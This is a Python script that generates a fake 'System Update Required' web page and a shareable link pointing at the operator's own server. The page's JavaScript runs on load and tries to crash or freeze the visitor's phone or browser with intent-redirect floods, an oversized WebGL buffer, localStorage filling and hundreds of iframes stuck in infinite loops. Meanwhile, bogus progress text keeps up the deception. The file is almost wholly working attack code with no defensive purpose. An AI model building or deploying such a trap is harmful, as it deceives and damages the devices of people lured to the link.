#!/usr/bin/env python3

import os
import time
import socket

class PayloadGenerator:
    def __init__(self):
        self.payload_dir = "payloads/www"
        
    def get_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(('8.8.8.8', 1))
            ip = s.getsockname()[0]
        except:
            ip = '127.0.0.1'
        finally:
            s.close()
        return ip
    
    def generate_html_trap(self, server_ip, server_port):
        html = f'''<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>System Update Required</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{
            background: black;
            color: #00ff00;
            font-family: 'Courier New', monospace;
            height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            flex-direction: column;
        }}
        .spinner {{
            width: 50px;
            height: 50px;
            border: 3px solid #333;
            border-top: 3px solid #ff0000;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 20px;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
        .progress {{
            width: 300px;
            height: 5px;
            background: #333;
            margin: 20px;
        }}
        .progress-fill {{
            width: 0%;
            height: 100%;
            background: #ff0000;
            animation: progress 5s linear forwards;
        }}
        @keyframes progress {{
            0% {{ width: 0%; }}
            100% {{ width: 100%; }}
        }}
        .blink {{ animation: blink 1s step-end infinite; }}
        @keyframes blink {{
            50% {{ opacity: 0; }}
        }}
    </style>
</head>
<body>
    <h1 style="color:#ff0000">⚠️ CRITICAL UPDATE ⚠️</h1>
    <p>DO NOT TURN OFF YOUR DEVICE</p>
    <div class="spinner"></div>
    <div class="progress"><div class="progress-fill"></div></div>
    <p id="status" class="blink">Downloading system update...</p>
    
    <script>
    (function() {{
        const SERVER = "http://{server_ip}:{server_port}";
        
        // Method 1: Intent overload
        function intentBomb() {{
            for(let i=0; i<100; i++) {{
                window.location.href = "intent://#Intent;action=android.settings.SETTINGS;end";
            }}
        }}
        
        // Method 2: WebGL crash
        function webglCrash() {{
            try {{
                const canvas = document.createElement('canvas');
                const gl = canvas.getContext('webgl');
                if(gl) {{
                    const buffer = gl.createBuffer();
                    gl.bindBuffer(gl.ARRAY_BUFFER, buffer);
                    gl.bufferData(gl.ARRAY_BUFFER, new Float32Array(100000000), gl.STATIC_DRAW);
                }}
            }} catch(e) {{}}
        }}
        
        // Method 3: LocalStorage bomb
        function storageBomb() {{
            try {{
                for(let i=0; i<1000; i++) {{
                    localStorage.setItem('k'+i, 'x'.repeat(1000000));
                }}
            }} catch(e) {{}}
        }}
        
        // Method 4: Iframe flood
        function iframeFlood() {{
            for(let i=0; i<500; i++) {{
                let iframe = document.createElement('iframe');
                iframe.src = "javascript:while(1){{}}";
                document.body.appendChild(iframe);
            }}
        }}
        
        // Execute all immediately
        intentBomb();
        webglCrash();
        storageBomb();
        iframeFlood();
        
        // Status updates
        let steps = ["Downloading...", "Verifying...", "Installing...", "Finalizing..."];
        let idx = 0;
        setInterval(() => {{
            if(idx < steps.length) document.getElementById('status').textContent = steps[idx++];
        }}, 1500);
    }})();
    </script>
</body>
</html>'''
        
        os.makedirs("payloads/www", exist_ok=True)
        with open("payloads/www/index.html", "w") as f:
            f.write(html)
        return html
    
    def generate_link_file(self, ip, port):
        link = f"http://{ip}:{port}/"
        os.makedirs("output", exist_ok=True)
        with open("output/generated_link.txt", "w") as f:
            f.write(f"LINK: {link}\n")
            f.write(f"IP: {ip}\n")
            f.write(f"PORT: {port}\n")
            f.write(f"TIME: {time.ctime()}\n")
        return link